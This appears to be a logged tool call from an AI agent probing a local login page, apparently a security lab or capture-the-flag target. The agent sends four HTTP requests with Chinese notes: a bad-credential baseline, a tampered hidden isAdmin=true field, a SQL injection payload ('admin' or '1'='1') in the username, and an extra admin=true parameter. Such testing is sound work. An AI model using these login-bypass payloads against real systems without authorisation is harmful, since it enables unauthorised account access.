# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"baseline_bad_creds","params":{"form":{"isAdmin":"false","password":"test","username":"test"},"max-body-size":4096,"method":"POST","timeout":10,"url":"http://127.0.0.1:32961/index.php"},"reason":"基线：错误凭据 + isAdmin=false","tool_name":"do_http_request"},{"identifier":"isadmin_true","params":{"form":{"isAdmin":"true","password":"test","username":"test"},"max-body-size":4096,"method":"POST","timeout":10,"url":"http://127.0.0.1:32961/index.php"},"reason":"隐藏字段 isAdmin 篡改为 true","tool_name":"do_http_request"},{"identifier":"sqli_username","params":{"form":{"isAdmin":"false","password":"x","username":"admin' or '1'='1"},"max-body-size":4096,"method":"POST","timeout":10,"url":"http://127.0.0.1:32961/index.php"},"reason":"用户名 SQL 注入绕过","tool_name":"do_http_request"},{"identifier":"extra_admin_param","params":{"form":{"admin":"true","isAdmin":"true","password":"test","username":"test"},"max-body-size":4096,"method":"POST","timeout":10,"url":"http://127.0.0.1:32961/index.php"},"reason":"附加 admin=true 参数","tool_name":"do_http_request"}],"identifier":"login_bypass_tests"}
```

